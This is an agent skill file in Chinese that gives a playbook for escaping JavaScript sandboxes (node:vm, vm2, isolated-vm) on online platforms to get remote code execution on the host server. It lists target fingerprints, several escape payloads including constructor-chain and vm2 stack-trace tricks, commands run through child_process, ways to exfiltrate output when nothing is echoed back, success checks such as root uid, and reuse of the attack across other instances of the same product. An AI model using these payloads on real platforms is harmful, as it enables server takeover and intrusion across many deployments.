---
name: js-sandbox-escape-rce
description: >-
  Use when 目标有「技能系统 / 插件 / 在线执行 JS」沙箱（vm2、node:vm、isolated-vm、Function 白名单）：
  从原型链污染或 constructor chain 逃逸到宿主，落到服务器 RCE，且同一产品多实例通用。
---

# 在线 JS 沙箱逃逸 → 宿主 RCE

## 指纹
- 平台提供「自定义技能 / 脚本 / 公式 / 工作流代码块」并能在线执行
- 返回结果是 JS 求值结果；错误信息暴露 `node:vm`、`vm2`、`isolated-vm`、`ContextifyContext`
- 常见于 AI Agent 平台、低代码、报表公式、Next.js 技能市场

## 逃逸原语（按成功率）
1. `this.constructor.constructor('return process')()` —— node:vm 未隔离
2. `({}).constructor.constructor` 同源；`(async()=>{}).constructor`
3. `process.mainModule.require('child_process')`（老 Node）
4. vm2 ≤3.9.19 系列：`Error.prepareStackTrace` 拿 `caller` 的 host 函数：
   ```js
   const e = new Error(); e.name = { toString: () => { try { throw new Error() } catch(x){ return x.stack } } };
   ```
   再 `hostFun.constructor('return process')()`
5. `import('node:child_process')` 动态导入绕过 require 白名单
6. 原型链污染 `Object.prototype.shell = 'node'; Object.prototype.env = {...}` 后打 `child_process` 调用点

## 落地
- 逃逸到 `process` 后：`process.mainModule.require('child_process').execSync('id')`
- 无回显时写文件到可读目录（`/tmp`、public/）再用 HTTP 读回
- 沙箱若限制超时（2s），用 `spawn` + detached 落盘结果

## 判据
- 返回 `uid=0(root)` 或 `process.version` → 已出沙箱
- 同一前端 bundle/产品名在其他实例复测 → 产品级 RCE（多实例适用）

## 注意
- 逃逸执行会留痕在平台审计日志（`/actuator/loggers` 打开 TRACE 时更明显）
- 先确认沙箱是否跑在独立容器；容器内 root 仍需按 `linux-privilege-escalation` 看宿主面
